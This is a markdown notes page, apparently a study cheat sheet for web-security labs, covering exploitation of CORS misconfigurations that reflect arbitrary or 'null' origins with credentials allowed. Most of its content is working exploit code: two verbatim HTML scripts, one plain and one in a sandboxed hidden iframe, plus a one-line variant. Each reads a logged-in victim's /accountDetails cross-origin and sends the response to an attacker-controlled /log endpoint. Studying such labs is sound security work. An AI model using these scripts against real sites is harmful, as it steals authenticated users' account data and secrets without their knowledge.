# CORS

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| CORS vulnerability with basic origin reflection | `/accountDetails` returns `Access-Control-Allow-Credentials: true` and reflects any `Origin` | Host a page that `fetch`/XHR GETs `/accountDetails` with `withCredentials=true`, then exfil `responseText` to your exploit log | Server reflects the attacker origin and allows credentials, so the victim's authenticated data is readable cross-origin |
| CORS vulnerability with trusted null origin | `/accountDetails`, reflects `Origin: null` + credentials | Deliver a sandboxed iframe (`sandbox="allow-scripts"`) whose `srcdoc` script XHRs `/accountDetails` with credentials and exfils the response | A sandboxed iframe's requests carry `Origin: null`, which the server trusts, so the authenticated data is readable |

## Notes

- Exploit shape: `var r=new XMLHttpRequest();r.open('get','https://TARGET/accountDetails',true);r.withCredentials=true;r.onload=()=>location='/log?key='+r.responseText;r.send();`
- Variants: trusted `null` origin (send from a `sandbox`ed iframe, `Origin: null`); trusted insecure subdomains reachable via XSS on `http://`.
- Needs `Access-Control-Allow-Credentials: true` + a reflected/overly-broad origin to be exploitable.

## Exploit scripts (verbatim)

Host on the exploit server. Replace `TARGET` with the lab host.

### Basic origin reflection
```html
<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get','https://TARGET/accountDetails',true);
    req.withCredentials = true;
    req.send();
    function reqListener() {
        location='/log?key='+this.responseText;
    };
</script>
```

### Trusted null origin
```html
<iframe style="display:none" sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="
<script>
    var xhr = new XMLHttpRequest();
    var url = 'https://TARGET';
    xhr.onreadystatechange = function() {
        if (xhr.readyState == XMLHttpRequest.DONE) { fetch('/log?key=' + xhr.responseText) }
    };
    xhr.open('GET', url + '/accountDetails', true);
    xhr.withCredentials = true;
    xhr.send(null);
</script>">
</iframe>
```
